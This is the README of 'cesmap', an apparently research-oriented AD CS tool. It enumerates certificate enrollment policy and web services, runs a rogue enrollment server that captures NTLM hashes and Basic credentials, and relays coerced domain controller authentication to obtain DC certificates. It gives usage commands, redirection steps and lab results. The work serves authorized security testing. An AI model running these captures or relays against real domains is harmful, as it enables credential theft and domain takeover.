# cesmap

CEP/CES enumerator, MS-XCEP client, MS-WSTEP enroller, `ntlmrelayx` plugin and
rogue policy/enrollment server. Tool T9 of the AD CS series, built around
hypothesis H15 (the discovery and policy layer as a separate trust boundary).

Status, 02/12/2026: 42 pytest tests pass. The policy and WSTEP layers were run
live against `lab.local` (see `LAB-CHECKLIST.md`, "Live acceptance"): the CEP
returns a policy with a WS-Security token, the UsernamePassword CES binding is
anonymous at IIS level (so it is not NTLM-relayable on a default install), and
the Kerberos binding refuses NTLM. One fix: `cesrelay` now configures logging,
because impacket's LOG has no handler when the wrapper is not ntlmrelayx's main.
The test suite (42 tests, re-run 03/12/2026) uses synthetic fixtures built
from the specs (GetPolicies request/response, WSTEP RST/RSTR for issued,
pending and denied, `msPKI-Enrollment-Servers` decoding, ACE decoding, a canned
NTLM exchange against the rogue server, and the relay plugin against the
installed impacket). The original 01/12/2026 status ("nothing executed against
`lab.local`") is superseded by the live runs above and in "Live run, 03/12/2026"
below. Not lab-confirmed: a successful CES enrollment (every CES request was
denied, `0x80092024`), the rogue server against a real client, and the
items under "Protocol details that are not confirmed".

## Why this exists

Every published AD CS audit looks at the CA and the templates. The layer above
them, which tells a client *where* to enroll and *with what identity*, is
rarely audited:

* **CEP** (Certificate Enrollment Policy) is a SOAP service that answers one
  question: which templates exist, and which CES URLs should the client use
  for them. A client that trusts a policy server will authenticate to whatever
  CES URL that policy names.
* **CES** (Certificate Enrollment Web Service) takes a WS-Trust
  `RequestSecurityToken` carrying a PKCS#10 and returns a certificate, a
  pending request ID, or a CA error.

That is a credential sink and a certificate-minting proxy that needs no CA
misconfiguration. `esc8.md` already flags CES/CEP relay as barely covered;
`new-attack-surface.md` H15 turns it into a testable hypothesis.

## Protocol primer

### The CEP flow (MS-XCEP)

One request, one response. The request is SOAP 1.2 with WS-Addressing:

```mermaid
sequenceDiagram
    participant C as Client (SRV01)
    participant P as CEP (IIS/WCF)
    C->>P: POST /ADPolicyProvider_CEP_Kerberos/service.svc/CEP
    Note right of C: Action .../IPolicy/GetPolicies<br/>client/lastUpdate + requestFilter
    P-->>C: 401 WWW-Authenticate: Negotiate (or NTLM)
    C->>P: POST + SPNEGO/NTLM
    P-->>C: 200 GetPoliciesResponse
    Note right of P: policyID, templates (name, OID, flags),<br/>CA list with cAURI (auth type, priority, renewalOnly)
    C->>C: pick template + CES URI by priority
```

The response is the interesting part. Each `policy` carries a
`policyOIDReference` that resolves through the `oIDs` table to the template
OID, plus flags that mirror the template attributes (`subjectNameFlags`,
`enrollmentFlags`, ...). Each `cA` carries `cAURI` entries with
`clientAuthentication` 1 anonymous, 2 Kerberos, 4 username/password, 8
certificate, a URI, a priority (lower wins) and `renewalOnly`.

Anonymous retrieval is the disclosure test: if `GetPolicies` answers 200
without credentials, any unauthenticated host learns the template names,
their OIDs, the CA name and every CES URL. If it answers 401, the scheme list
in `WWW-Authenticate` says which identities are accepted.

### The CES flow (MS-WSTEP)

```mermaid
sequenceDiagram
    participant C as Client
    participant S as CES (IIS/WCF)
    participant A as CA (ICPR/RPC)
    C->>S: POST .../service.svc/CES (RST, PKCS#10 in BinarySecurityToken)
    S->>A: forward request
    alt issued
        A-->>S: certificate chain
        S-->>C: 200 RSTR: DispositionMessage "Issued" + PKCS#7 token
    else pending (manager approval)
        A-->>S: request ID
        S-->>C: 200 RSTR: DispositionMessage "Pending" + RequestID
    else refused
        A-->>S: HRESULT (CERTSRV_E_*)
        S-->>C: SOAP fault with the HRESULT text
    end
```

The template is carried inside the PKCS#10 as a Microsoft request extension:
`szOID_ENROLL_CERTTYPE` (1.3.6.1.4.1.311.20.2) with the template `cn`, and
optionally `szOID_CERTIFICATE_TEMPLATE` (1.3.6.1.4.1.311.21.7) with the
template OID and version. The OID is exactly what the CEP response publishes,
so `cesmap enroll --template Machine --cep-url <CEP>` resolves name to OID
from the policy.

### The trust boundary (H15)

```mermaid
flowchart LR
    G[GPO / registry<br/>policy server URL] --> CEP[CEP]
    CEP -- policy: templates + CES URLs --> CL[Enrolling client]
    CL -- machine or user credential --> CES[CES]
    CES --> CA[(CA)]
    ATK[Attacker] -. write msPKI-Enrollment-Servers .-> AD[(AD: pKIEnrollmentService)]
    AD -. same URL list the policy returns .-> CEP
    ATK -. rogue CEP .-> CL
    CL -. credential .-> ROGUE[Rogue CEP/CES]
    ROGUE -. relay NTLM .-> CES
```

Two ways to move the client's credential:

1. Rewrite `msPKI-Enrollment-Servers` on the CA's `pKIEnrollmentService`
   object. Clients that discover CES through AD then talk to the attacker.
2. Control the CEP URL the client is configured with (GPO or registry). The
   policy response itself then names the attacker's CES.

Both put an NTLM or Basic authenticator in front of the attacker, and the
relay turns it into a certificate on the real CA.

### Authentication bindings and relayability

| Binding | Path suffix | IIS offers | Relayable? |
|---|---|---|---|
| Kerberos | `_CES_Kerberos/service.svc/CES` | `Negotiate` (Kerberos) | No for NTLM relay. A relayed Type 1 is refused; Kerberos relay is a separate problem. |
| UsernamePassword | `_CES_UsernamePassword/service.svc/CES` | **anonymous at IIS level**, WS-Security UsernameToken in the body | **No on a default install** (measured 02/12/2026: no NTLM challenge is offered, so there is nothing to relay). Becomes relayable only if Windows Authentication is enabled on the vdir by hand. |
| Certificate | `_CES_Certificate/service.svc/CES` | TLS client certificate | Nothing to relay; the certificate is the authenticator. |

A "Kerberos-only" CES is therefore not a fix by itself if an NTLM-capable CEP,
or an NTLM-capable username/password CES, is reachable.

## Install

```sh
cd cesmap
python3 -m venv --system-site-packages .venv   # system impacket, cryptography, ldap3
.venv/bin/python -m pytest -q                  # 42 passed
./bin/cesmap --help
```

`.venv` is gitignored. `pip install -e .` also installs the `cesmap` and
`cesrelay` entry points.

## Commands

### `cesmap policy`

```sh
# anonymous disclosure test
./bin/cesmap policy --url https://10.0.0.11/ADPolicyProvider_CEP_Kerberos/service.svc/CEP

# authenticated, machine account over NTLM
./bin/cesmap policy --url https://ca01.lab.local/ADPolicyProvider_CEP_UsernamePassword/service.svc/CEP \
    --auth ntlm -u 'LAB\SRV01$' -p '...'

# Kerberos (kinit first) and WS-Security username token
./bin/cesmap policy --url https://ca01.lab.local/ADPolicyProvider_CEP_Kerberos/service.svc/CEP --auth kerberos
./bin/cesmap policy --url https://ca01.lab.local/ADPolicyProvider_CEP_UsernamePassword/service.svc/CEP \
    --auth wsse -u alice -p '...'
```

Prints the HTTP status, the offered auth schemes, and the parsed policy:
templates with OID, schema, enroll/autoEnroll, validity, key length, flag
decoding and extension OIDs, then every CA with its CES URIs, auth types,
priority and renewalOnly. `--json` for machines, `--raw` for the exact SOAP.

Exit codes: `0` parsed 200, `3` 401 (authentication required), `1` error.
`3` is the anonymous-disclosure result and is not a failure of the tool.

### `cesmap enroll`

```sh
# generate a key and CSR, template resolved from the CEP policy
./bin/cesmap enroll \
    --url https://ca01.lab.local/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES \
    --template Machine --cep-url https://ca01.lab.local/ADPolicyProvider_CEP_UsernamePassword/service.svc/CEP \
    --generate --auth ntlm -u 'LAB\SRV01$' -p '...' --out loot/srv01.pfx

# user certificate with a UPN SAN, and a SID URL SAN for strong mapping
./bin/cesmap enroll ... --template User --generate --upn alice@lab.local \
    --sid S-1-5-21-100-200-300-1105 --out loot/alice.pfx

# submit an existing PKCS#10
./bin/cesmap enroll ... --csr request.pem --out loot/request.pem
```

Prints the HTTP status, the disposition and, on refusal, the mapped CA code:

```
state=denied disposition=None 0x80094012 CERTSRV_E_TEMPLATE_DENIED (the template permissions do not allow this caller to enroll)
state=pending disposed=pending requestID=1234
state=issued
```

The issued PKCS#7 becomes a PFX with the generated key (the leaf is matched by
public key, so chain order does not matter). `--csr` cannot produce a PFX
because the request carries no private key; the chain is written as PEM.

### `cesmap enum-ad`

```sh
./bin/cesmap enum-ad --dc-ip 10.0.0.10 -u alice -p '...' -d lab.local
```

Lists every `pKIEnrollmentService` object under `CN=Enrollment Services`, its
dNSHostName, CA subject, published templates, the decoded
`msPKI-Enrollment-Servers` entries (priority, auth type, renewalOnly,
key-based renewal, URI) and, from the DACL, every trustee that can rewrite
that attribute: a direct `WRITE_PROP` ACE for the schemaIDGUID, an
object-type-less `WRITE_PROP`, FullControl/GenericWrite, WriteDacl or
WriteOwner. That is the H15 precondition in one line.

The CEP URLs are also swept out of `CN=Public Key Services` when present. AD
does not hold them by default (they live in GPO/registry), so "none found" is
the normal answer and the GPO path is recorded separately in the checklist.

### `cesmap rogue-server` (H15 harness)

```sh
openssl req -x509 -newkey rsa:2048 -nodes -keyout rogue.key -out rogue.pem -days 2 -subj "/CN=rogue.lab.local"
sudo ./bin/cesmap rogue-server --listen 0.0.0.0:443 --cert rogue.pem --key rogue.key \
    --policy-name "ESC Enrollment Policy" --ca-name LAB-CA01-CA --out loot/rogue
```

It answers `GetPolicies` with a policy whose `cAURI` points at itself (or at
`--ces-url`), challenges with NTLM and Basic, and records:

* `loot/rogue/ntlm-hashes.txt`, hashcat 5500: `USER::DOMAIN:challenge:proof:blob`
* `loot/rogue/basic-creds.txt`
* `loot/rogue/captures.jsonl`, with path, client address and timestamp

The CES path returns a `CERTSRV_E_ENROLL_DENIED` fault after the capture: a
rogue server cannot mint a certificate without the CA, and pretending to would
corrupt the evidence. The capture is the result; the relay is what turns it
into a certificate.

To point domain clients at it, either write the URL list the CA publishes:

```sh
# documented tool path (Enterprise Admins by default)
certutil -config "ca01.lab.local\LAB-CA01-CA" \
  -enrollmentserverUrl https://kali01.lab.local/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES Username 1
```

or set the attribute directly (what `certutil` does), careful to keep the
five-field newline format:

```
priority\nauthentication\nrenewalOnly\nuri\nkeyBasedRenewal
```

or change the client's policy server (GPO: Computer Configuration, Windows
Settings, Security Settings, Public Key Policies, Certificate Services Client
- Certificate Enrollment Policy). Revert with the same command against the
original URL; the negative control is in the checklist.

## Relay (`cesrelay`)

```sh
sudo .venv/bin/python -m cesmap.relay.cesrelay \
    --target https://ca01.lab.local/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES \
    --template DomainController --listen-port 80 --lootdir loot
```

Then coerce a DC or member server to authenticate to this host (PrinterBug,
PetitPotam, DFSCoerce, or WebDAV). On success it writes
`loot/DC01.pfx` (identity from the issued SAN) and the raw WSTEP response.

```mermaid
sequenceDiagram
    participant V as Victim (DC01$)
    participant R as cesrelay (KALI01)
    participant S as CES
    V->>R: NTLM Type 1 (coerced)
    R->>S: POST RST + NTLM Type 1
    S-->>R: 401 NTLM Type 2
    R-->>V: NTLM Type 2 (same challenge)
    V-->>R: NTLM Type 3
    R->>S: POST RST + NTLM Type 3
    S-->>R: 200 RSTR with the DC certificate
    R->>R: write DC01.pfx
```

Why a wrapper instead of `ntlmrelayx.py -t ... --adcs`: the stock `--adcs`
attack posts the `/certsrv/certfnsh.asp` Web Enrollment form, and
`ntlmrelayx.py` has no command-line switch to load an external client/attack
pair. `cesrelay` registers `CESRelayClient`/`CESHTTPSRelayClient` on the
HTTP/HTTPS schemes and `CESAttack` as the attack, then starts impacket's
`HTTPRelayServer`. The classes follow the stock interfaces, so they can also
be copied into an impacket tree (`clients/` + `attacks/httpattacks/`) and
loaded by the normal plugin discovery (`PROTOCOL_CLIENT_CLASSES`,
`PROTOCOL_ATTACK_CLASS`).

Targets that are not CES URLs fall back to the stock certsrv attack, so a
single wrapper run does not break an `--adcs` workflow. TLS verification on
the relay target is off by default (lab CA); `CESRELAY_VERIFY=1` enables it.

## Layout

```
cesmap/
  cli.py            policy | enroll | enum-ad | rogue-server
  soap.py           SOAP 1.2 envelope, GetPolicies builder, action/content-type
  xcep.py           GetPoliciesResponse parser and report
  wstep.py          RST builder, RSTR/fault parser, disposition handling
  csr.py            PKCS#10 with UPN/SID SAN and template extensions, PFX writer
  codes.py          CERTSRV_E_* table and descriptions
  transport.py      none | basic | wsse | ntlm | kerberos HTTP POST
  ad.py             pKIEnrollmentService, msPKI-Enrollment-Servers, DACL writers
  rogue.py          rogue CEP/CES capture server
  relay/
    cesrelayclient.py   ntlmrelayx client (WSTEP over NTLM)
    cesattack.py        ntlmrelayx attack (parse RSTR, write PFX)
    cesrelay.py         wrapper that registers both and starts the relay server
tests/              42 tests, synthetic fixtures
bin/cesmap          shim, no install needed
```

## Protocol details that are not confirmed

These are implemented as described but not yet verified against a live 2025
server; the checklist has an explicit check for each:

* `msPKI-Enrollment-Servers` five-field layout. Priority, auth and renewal
  fields are confirmed by certutil/PKI module behaviour and msldap; the fifth
  field is treated as key-based renewal. The CAURI equivalents are
  MS-XCEP 3.1.4.1.3.5.
* The `ValueType="#PKCS7"` attribute on the request `BinarySecurityToken`,
  copied from the MS-WSTEP 4.1.1.1 example even though the payload is a
  PKCS#10. If a real CES rejects it, drop the attribute.
* Whether a CES resolves the template from `szOID_ENROLL_CERTTYPE` (name) or
  requires `szOID_CERTIFICATE_TEMPLATE` (OID). Both are sent when the OID is
  known.
* The `clientAuthentication` value 2 means "Transport Kerberos"; a CES that
  offers Negotiate over HTTP without NTLM cannot be relayed (test covers the
  refusal, the lab confirms the response).
* The exact SOAP fault shape WCF uses for a CA refusal (faultstring vs
  Detail). The parser scans both and any HRESULT in the body.
* CEP URLs in AD: no standard location found in the open specs; the tool
  reports only what is actually in `CN=Public Key Services`.

## Scope and safety

Only run this against systems you are authorized to test. The relay and the
rogue server capture credentials, which is destructive to operational
security even when nothing is modified; use the lab, and restore the CES URL
after the H15 steps.

## Live run, 03/12/2026 (wave 3 block 11, H15)

The rogue server was exercised against `lab.local` from SRV01, the real CEP was
made to serve the rogue CES URL through `msPKI-Enrollment-Servers`, and the
built-in enrollment client was pointed at it. Two real bugs surfaced and are
fixed in `cesmap/rogue.py`:

1. **Every anonymous POST answered with one malformed header value**
   `WWW-Authenticate: NTLM, Basic realm="Enrollment"`. A client cannot parse
   two schemes from one value, so neither curl nor the Windows client ever
   started a handshake. The 401 now sends two separate `WWW-Authenticate`
   header lines (`NTLM`, then `Basic`), which `_send` supports by accepting a
   list of pairs.
2. **The Type 2 message advertised its payload at offset 56 while the header
   it actually built is 48 bytes** (`NEGOTIATE_VERSION` is not in the flags, so
   there is no version field). curl rejected it with "bad type-2 message.
   Target Info Offset Len is set incorrect by the peer" and the Windows client
   reset the connection. `header_len` is now 48; the fixed server captures a
   valid hashcat 5500 line from `curl --ntlm`.

The `tests/test_rogue.py` response helper also collapsed duplicate headers in
its dict, which hid bug 1; it now joins them. Suite: 42 passed.

What the live run measured (see `results/h15.md` and
`evidence/04-hypotheses/h15/`, lab notes, not published):

* A client that speaks NTLM leaks a crackable NTLMv2 hash to the rogue CES
  (`alice::LAB:...`, positive control with `curl --ntlm` from SRV01).
* The **built-in Windows enrollment client does not**. After following the
  rogue URL from the policy it aborts with
  `WS_E_SERVER_REQUIRES_NTLM_AUTH (0x803d001e)`: it wants Negotiate and will
  not fall back to NTLM against the endpoint. No credential was sent.
* The CEP caches the cAURI list in IIS: rewriting
  `msPKI-Enrollment-Servers` and restarting CertSvc does **not** change the
  policy response, `iisreset` does.
